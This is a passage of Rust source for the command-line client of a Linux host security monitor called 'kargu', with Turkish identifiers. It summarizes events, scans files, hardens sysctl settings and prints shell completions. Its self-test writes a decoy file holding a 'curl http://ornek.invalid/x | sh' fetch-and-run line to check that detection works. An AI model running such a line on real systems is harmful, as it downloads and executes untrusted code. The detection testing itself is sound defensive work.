    println!("  Sertlik: {} / {} ayar uygun", v.pointer("/sertlik/uygun").and_then(Value::as_u64).unwrap_or(0), v.pointer("/sertlik/toplam").and_then(Value::as_u64).unwrap_or(0));
    let yonetim = v.pointer("/yetki/yonetim").and_then(Value::as_bool) == Some(true);
    println!("  Yetkiniz: {}", if yonetim { "yönetim (eylemler açık)".to_string() } else { format!("yalnız okuma (eylemler için '{}' grubu)", str_al(&v, "/yetki/yonetici_grubu")) });
    0
}

fn ozet(c: &Cikti) -> i32 {
    let y = match istek(&c.ayar.soket, json!({"istek": "son_olaylar", "adet": 500})) {
        Ok(y) if y["tur"] == "hata" => return hata(str_al(&y, "/mesaj")),
        Ok(y) => y,
        Err(e) => return hata(&e),
    };
    let sinir = kargu::simdi_ms().saturating_sub(24 * 3600 * 1000);
    let liste: Vec<&Value> = y["liste"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|k| k.pointer("/olay/zaman_ms").and_then(Value::as_u64).unwrap_or(0) >= sinir)
        .collect();
    let mut onem = std::collections::BTreeMap::<u8, u64>::new();
    let mut tur = std::collections::HashMap::<String, u64>::new();
    let mut ozne = std::collections::HashMap::<String, u64>::new();
    let mut yz = 0;
    for k in &liste {
        let o = Onem::addan(str_al(k, "/degerlendirme/onem")).unwrap_or(Onem::Bilgi);
        *onem.entry(o as u8).or_default() += 1;
        *tur.entry(str_al(k, "/olay/tur").to_string()).or_default() += 1;
        if o >= Onem::Orta {
            *ozne.entry(str_al(k, "/olay/ozne").to_string()).or_default() += 1;
        }
        if str_al(k, "/degerlendirme/kaynak") == "yz" {
            yz += 1;
        }
    }
    let sirala = |m: std::collections::HashMap<String, u64>| {
        let mut v: Vec<_> = m.into_iter().collect();
        v.sort_by(|a, b| b.1.cmp(&a.1).then(a.0.cmp(&b.0)));
        v.truncate(8);
        v
    };
    let (tur, ozne) = (sirala(tur), sirala(ozne));
    if c.json {
        println!("{}", serde_json::to_string_pretty(&json!({
            "toplam": liste.len(), "yz_aciklamali": yz,
            "onem": onem.iter().map(|(o, n)| (Onem::skordan(*o * 20).ad().to_string(), *n)).collect::<std::collections::BTreeMap<_, _>>(),
            "turler": tur, "ozneler": ozne,
        })).unwrap_or_default());
        return 0;
    }
    println!("Son 24 saat: {} olay ({} tanesi YZ açıklamalı)", liste.len(), yz);
    for o in [Onem::Kritik, Onem::Yuksek, Onem::Orta, Onem::Dusuk, Onem::Bilgi] {
        let n = onem.get(&(o as u8)).copied().unwrap_or(0);
        let cubuk = "█".repeat((n as usize).min(40));
        println!("  {}{:<7}{} {:>4} {cubuk}", c.renk.onem(o), o.ad(), c.renk.sifir(), n);
    }
    println!("\nEn sık türler:");
    for (t, n) in &tur {
        println!("  {n:>4}  {t}");
    }
    if !ozne.is_empty() {
        println!("\nEn sık özneler (orta ve üstü):");
        for (o, n) in &ozne {
            println!("  {n:>4}  {o}");
        }
    }
    0
}

fn eylem(ayar: &Ayar, e: &str, hedef: &str) -> i32 {
    if kural::EylemTuru::koddan(e).is_none() {
        let gecerli: Vec<_> = kural::EylemTuru::HEPSI.iter().map(|x| x.kod()).collect();
        return hata(&format!("bilinmeyen eylem '{e}' (geçerli: {})", gecerli.join(", ")));
    }
    match istek(&ayar.soket, json!({"istek": "eylem", "eylem": e, "hedef": hedef})) {
        Ok(v) => {
            let ok = v["tur"] == "tamam";
            if ok {
                println!("{}", str_al(&v, "/mesaj"));
            } else {
                eprintln!("kargu: {}", str_al(&v, "/mesaj"));
            }
            i32::from(!ok)
        }
        Err(e) => hata(&e),
    }
}

fn tara(ayar: &Ayar, dosya: &str, yz: bool, r: &Renk) -> i32 {
    let yol = std::fs::canonicalize(dosya).map(|p| p.to_string_lossy().into_owned()).unwrap_or_else(|_| dosya.to_string());
    let indirme = kargu::proc::indirme_dizininde_mi(&yol);
    let Some(o) = kargu::dosya::dosya_olayi(&yol, indirme).or_else(|| {
        // İlgisiz tür bile olsa içeriği tara (elle istendi).
        let mut f = std::fs::File::open(&yol).ok()?;
        let rap = kargu::tara::rapor(&yol, &mut f).ok()?;
        Some(
            kargu::olay::Olay::yeni(kargu::olay::Tur::TehlikeliDosya, yol.clone(), "elle tarama", json!({"yol": yol, "boy": rap.boy}))
                .isaretler(rap.isaretler),
        )
    }) else {
        return hata(&format!("{dosya} okunamadı"));
    };
    let k = kural::degerlendir(&o);
    println!("İşaretler: {}", if o.isaretler.is_empty() { "-".into() } else { o.isaretler.join(", ") });
    kayit_yazdir(&kargu::analiz::kayit_json("olay", &o, &k), r);
    if yz {
        let mut i = kargu::yz::YzIstemci::yeni(ayar);
        let t = Instant::now();
        println!("{}YZ'ye soruluyor ({} @ {}, en çok {} ms)…{}", r.soluk(), ayar.yz_model, ayar.yz_adres, ayar.yz_zaman_asimi_ms, r.sifir());
        match i.degerlendir(&o, &k) {
            Ok(d) => {
                kayit_yazdir(&kargu::analiz::kayit_json("guncelleme", &o, &d), r);
            }
            Err(e) => println!(
                "YZ kullanılamadı ({e}, {} ms) → kural motorunun yukarıdaki sonucu geçerli.",
                t.elapsed().as_millis()
            ),
        }
    }
    i32::from(k.onem >= Onem::Yuksek) * 3
}

fn sertlik() -> i32 {
    let b = kargu::sertlik::denetle();
    let mut kotu = 0;
    for x in &b {
        let d = x.deger.map(|d| d.to_string()).unwrap_or_else(|| "yok".into());
        let isaret = if x.uygun { "✔" } else { "✘" };
        if !x.uygun {
            kotu += 1;
        }
        println!("{isaret} {:<42} {:>4} (önerilen {:>3})  {}", x.anahtar, d, x.onerilen, x.aciklama);
    }
    println!("\n{} / {} ayar uygun.{}", b.len() - kotu, b.len(), if kotu > 0 { " Uygulamak için: sudo kargu sertlestir" } else { "" });
    i32::from(kotu > 0)
}

fn sertlestir(ayar: &Ayar) -> i32 {
    if unsafe { libc::geteuid() } != 0 {
        // Root değilse servisten iste (yönetici grubu yeter).
        return basit(ayar, json!({"istek": "sertlestir"}));
    }
    let mut hata_var = false;
    for (k, r) in kargu::sertlik::uygula("/etc/sysctl.d/99-kargu.conf") {
        match r {
            Ok(()) => println!("✔ {k}"),
            Err(e) => {
                hata_var = true;
                println!("✘ {k}: {e}")
            }
        }
    }
    i32::from(hata_var)
}

/// Uçtan uca öz sınama: /tmp'ye zararsız ama kalıp içeren bir deneme
/// dosyası yazar, olayın akıştan gelmesini bekler, dosyayı siler.
fn dene(ayar: &Ayar, r: &Renk) -> i32 {
    let mut akis = match ipc::baglan(&ayar.soket) {
        Ok(s) => s,
        Err(e) => return hata(&format!("{}: {e}", ayar.soket)),
    };
    if writeln!(akis, "{}", json!({"istek": "abone"})).is_err() {
        return hata("abone olunamadı");
    }
    let mut okuyucu = BufReader::new(akis.try_clone().expect("soket"));
    let mut ilk = String::new();
    if okuyucu.read_line(&mut ilk).is_err() || ilk.contains("\"hata\"") {
        return hata(ilk.trim());
    }
    let yol = format!("/tmp/kargu-deneme-{}.sh", std::process::id());
    let icerik = "#!/bin/sh\n# Kargu öz sınaması — zararsız, çalıştırılmaz\n# curl http://ornek.invalid/x | sh\nexit 0\n";
    let t = Instant::now();
    if let Err(e) = std::fs::write(&yol, icerik) {
        return hata(&format!("{yol}: {e}"));
    }
    println!("Deneme dosyası yazıldı: {yol}");
    akis.set_read_timeout(Some(Duration::from_secs(1))).ok();
    let mut bulundu = None;
    let mut satir = String::new();
    while t.elapsed() < Duration::from_secs(5) && bulundu.is_none() {
        satir.clear();
        if okuyucu.read_line(&mut satir).unwrap_or(0) == 0 {
            continue;
        }
        if let Ok(k) = serde_json::from_str::<Value>(&satir).map(temiz) {
            if str_al(&k, "/olay/ozne") == yol {
                bulundu = Some((t.elapsed(), k));
            }
        }
    }
    let _ = std::fs::remove_file(&yol);
    match bulundu {
        Some((sure, k)) => {
            println!("{}✔ Kalkan çalışıyor:{} olay {} ms'de geldi, skor {} ({}).",
                if r.0 { "\x1b[1;32m" } else { "" }, r.sifir(), sure.as_millis(),
                k.pointer("/degerlendirme/skor").and_then(Value::as_u64).unwrap_or(0), str_al(&k, "/degerlendirme/onem"));
            println!("  Deneme dosyası silindi.");
            0
        }
        None => {
            println!("✘ 5 sn içinde olay gelmedi. /tmp izleniyor mu (izlenen_dizinler)? Aynı dosya 60 sn içinde denendiyse tekrar birleştirilmiş olabilir.");
            1
        }
    }
}

fn tarih_metni(ms: u64) -> String {
    let mut t = (ms / 1000) as libc::time_t;
    let mut tm: libc::tm = unsafe { std::mem::zeroed() };
    unsafe { libc::localtime_r(&mut t, &mut tm) };
    format!("{:02}.{:02}.{} {:02}:{:02}", tm.tm_mday, tm.tm_mon + 1, tm.tm_year + 1900, tm.tm_hour, tm.tm_min)
}

fn boy_metni(b: u64) -> String {
    match b {
        0..=1023 => format!("{b} B"),
        1024..=1048575 => format!("{:.1} KB", b as f64 / 1024.0),
        _ => format!("{:.1} MB", b as f64 / 1048576.0),
    }
}

const KOMUTLAR: &str = "durum ozet izle olaylar olay portlar cihazlar sertlik eylem sor izinler izin karantina politika sertlestir tara dene panel tamamla yardim";

fn tamamla(kabuk: &str) -> i32 {
    let eylemler: Vec<&str> = kural::EylemTuru::HEPSI.iter().map(|e| e.kod()).collect();
    match kabuk {
        "bash" => {
            println!(r#"# kargu bash tamamlama — ~/.bashrc: eval "$(kargu tamamla bash)"
_kargu() {{
    local cur prev; cur="${{COMP_WORDS[COMP_CWORD]}}"; prev="${{COMP_WORDS[COMP_CWORD-1]}}"
    if [ "$COMP_CWORD" -eq 1 ]; then COMPREPLY=($(compgen -W "{KOMUTLAR}" -- "$cur")); return; fi
    case "${{COMP_WORDS[1]}}:$prev" in
        eylem:eylem) COMPREPLY=($(compgen -W "{e}" -- "$cur"));;
        izin:izin) COMPREPLY=($(compgen -W "ekle sil" -- "$cur"));;
        izin:ekle|izin:sil) COMPREPLY=($(compgen -W "cihaz surec port dosya onyukleme" -- "$cur"));;
        karantina:karantina) COMPREPLY=($(compgen -W "geri sil" -- "$cur"));;
        politika:politika) COMPREPLY=($(compgen -W "usb calistirma yz model esik" -- "$cur"));;
        politika:usb|politika:calistirma) COMPREPLY=($(compgen -W "uyar engelle" -- "$cur"));;
        politika:yz) COMPREPLY=($(compgen -W "evet hayir" -- "$cur"));;
        olaylar:--onem|izle:--esik) COMPREPLY=($(compgen -W "kritik yüksek orta düşük bilgi" -- "$cur"));;
        olaylar:--tur) COMPREPLY=($(compgen -W "ag. cihaz. surec. dosya. tarayici. cekirdek. sertlik. kalkan." -- "$cur"));;
        tamamla:tamamla) COMPREPLY=($(compgen -W "bash zsh" -- "$cur"));;
        tara:*) COMPREPLY=($(compgen -f -- "$cur"));;
        *) COMPREPLY=($(compgen -W "--json --hepsi --ara --onem --tur --bildirim --esik --yz" -- "$cur"));;
    esac
}}
complete -F _kargu kargu"#, e = eylemler.join(" "));
            0
        }
        "zsh" => {
            println!(r#"# kargu zsh tamamlama — ~/.zshrc: eval "$(kargu tamamla zsh)"
_kargu() {{
    if (( CURRENT == 2 )); then compadd {KOMUTLAR}; return; fi
    case "$words[2]:$words[CURRENT-1]" in
        eylem:eylem) compadd {e};;
        izin:izin) compadd ekle sil;;
        izin:ekle|izin:sil) compadd cihaz surec port dosya onyukleme;;
        karantina:karantina) compadd geri sil;;
        politika:politika) compadd usb calistirma yz model esik;;
        politika:usb|politika:calistirma) compadd uyar engelle;;
        politika:yz) compadd evet hayir;;
        olaylar:--onem|izle:--esik) compadd kritik yüksek orta düşük bilgi;;
        tamamla:tamamla) compadd bash zsh;;
        tara:*) _files;;
        *) compadd -- --json --hepsi --ara --onem --tur --bildirim --esik --yz;;
    esac
}}
compdef _kargu kargu"#, e = eylemler.join(" "));
            0
        }
        k => hata(&format!("desteklenmeyen kabuk '{k}' (bash, zsh)")),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn kacis_dizileri_temizlenir() {
        let v = temiz(json!({"ozet": "a\u{1b}]52;c;eA==\u{7}b", "liste": ["x\u{9b}31m", "satır\nsekme\t"]}));
        let s = v.to_string();
        assert!(!s.contains('\u{1b}') && !s.contains('\u{7}') && !s.contains('\u{9b}'));
        assert_eq!(v["liste"][1], "satır\nsekme\t");
        assert!(v["ozet"].as_str().unwrap().contains("\\u{1b}"));
    }
}
